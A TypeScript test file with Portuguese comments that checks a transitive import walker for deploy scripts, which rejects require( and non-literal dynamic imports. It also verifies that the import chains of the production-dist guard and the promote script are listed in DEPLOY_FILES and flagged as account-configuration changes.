/** Os especificadores que `file` importa; lança em `require(` e em `import(` sem string literal. */
function importSpecifiers(file: string, source: string): string[] {
  if (/\brequire\s*\(/.test(source)) {
    throw new Error(`${file}: require( não é seguido`);
  }
  const dynamic = [...source.matchAll(/\bimport\s*\(\s*([^)]*)\)/g)].map((m) =>
    String(m[1]).trim()
  );
  const opaque = dynamic.find((arg) => !/^(['"])[^'"`]+\1$/.test(arg));
  if (opaque !== undefined) {
    throw new Error(`${file}: import(${opaque}) não é string literal`);
  }
  const fixed = [...source.matchAll(/\b(?:from|import)\s*['"]([^'"]+)['"]/g)].map((m) =>
    String(m[1])
  );
  return [...fixed, ...dynamic.map((arg) => arg.slice(1, -1))];
}

/**
 * Os arquivos locais que `file` importa, de forma transitiva (caminhos a partir de `root`). Falha
 * em qualquer import que não saiba seguir, para que uma troca futura obrigue a decidir (#665).
 */
function localImports(root: string, file: string, seen = new Set<string>()): Set<string> {
  const source = readFileSync(join(root, file), 'utf8');
  for (const spec of importSpecifiers(file, source)) {
    const target = followedSpecifier(file, spec);
    if (target !== null && !seen.has(target)) {
      seen.add(target);
      localImports(root, target, seen);
    }
  }
  return seen;
}

describe('caminhador de imports do DEPLOY_FILES (#665)', () => {
  function walk(files: Record<string, string>): string[] {
    const dir = mkdtempSync(join(tmpdir(), 'imports-665-'));
    try {
      for (const [name, body] of Object.entries(files)) {
        mkdirSync(join(dir, posix.dirname(name)), { recursive: true });
        writeFileSync(join(dir, name), body);
      }
      return [...localImports(dir, 'a/entry.mjs')].sort();
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }

  it('segue relativos (estáticos, reexport e import literal) e ignora node:', () => {
    expect(
      walk({
        'a/entry.mjs':
          "import { x } from 'node:fs';\nimport {\n  y,\n} from '../b/y.ts';\nexport { z } from './z.mjs';\nawait import('./w.mjs');\nimport.meta.url;\n",
        'b/y.ts': "import './side.ts';\n",
        'b/side.ts': '',
        'a/z.mjs': '',
        'a/w.mjs': '',
      })
    ).toEqual(['a/w.mjs', 'a/z.mjs', 'b/side.ts', 'b/y.ts']);
  });

  for (const [what, body, message] of [
    ['pacote', "import { x } from '@gabi/catalog';", '@gabi/catalog'],
    ['alias @lib', "import { x } from '@lib/site-origin';", '@lib/site-origin'],
    ['alias @ui', "import '@ui/button';", '@ui/button'],
    ['require(', "const x = require('./b.mjs');", 'require('],
    ['import( com crase', 'await import(`./b.mjs`);', 'import(`./b.mjs`)'],
    ['import( com variável', 'await import(name);', 'import(name)'],
  ] as const) {
    it(`falha em ${what}, dizendo o arquivo e o especificador`, () => {
      let error: unknown;
      try {
        walk({ 'a/entry.mjs': `import './ok.mjs';\n`, 'a/ok.mjs': body });
      } catch (caught) {
        error = caught;
      }
      expect(String(error)).toContain('a/ok.mjs');
      expect(String(error)).toContain(message);
    });
  }
});

describe('arquivos de que a trava do dist depende (#665)', () => {
  const ROOT = join(import.meta.dirname, '..', '..');

  /** Os imports locais de `entry`, todos no DEPLOY_FILES; devolve a lista para fixar no teste. */
  function guardedImports(entry: string): string[] {
    const imported = [...localImports(ROOT, entry)].sort();
    expect(imported.filter((path) => !(DEPLOY_FILES as readonly string[]).includes(path))).toEqual(
      []
    );
    return imported;
  }

  it('production-dist.mjs, site-origin.ts e production-base.ts dão accountConfig', () => {
    for (const path of [
      'apps/web/scripts/production-dist.mjs',
      'apps/web/src/lib/site-origin.ts',
      'apps/web/src/lib/production-base.ts',
    ]) {
      const added = ["export const DEFAULT_SITE_ORIGIN = 'https://outro.example';"];
      expect(classifyRisk([{ path, status: 'M', added }]).accountConfig).toBe(true);
      expect(classifyRisk([{ path, status: 'D', added: [] }]).accountConfig).toBe(true);
    }
  });

  it('a cadeia da trava do dist está no DEPLOY_FILES e é a lista fixa (mudou: revise a lista)', () => {
    expect(guardedImports('apps/web/scripts/assert-production-dist.mjs')).toEqual([
      'apps/web/scripts/production-dist.mjs',
      'apps/web/src/lib/production-base.ts',
      'apps/web/src/lib/site-origin.ts',
      'packages/catalog/src/cloudflare-account.ts',
    ]);
  });

  it('a cadeia do promote.mjs está no DEPLOY_FILES e é a lista fixa (mudou: revise a lista)', () => {
    expect(guardedImports('scripts/ci/promote.mjs')).toEqual([
      'packages/catalog/src/cloudflare-account.ts',
      'scripts/ci/plan.mjs',
    ]);
  });
});
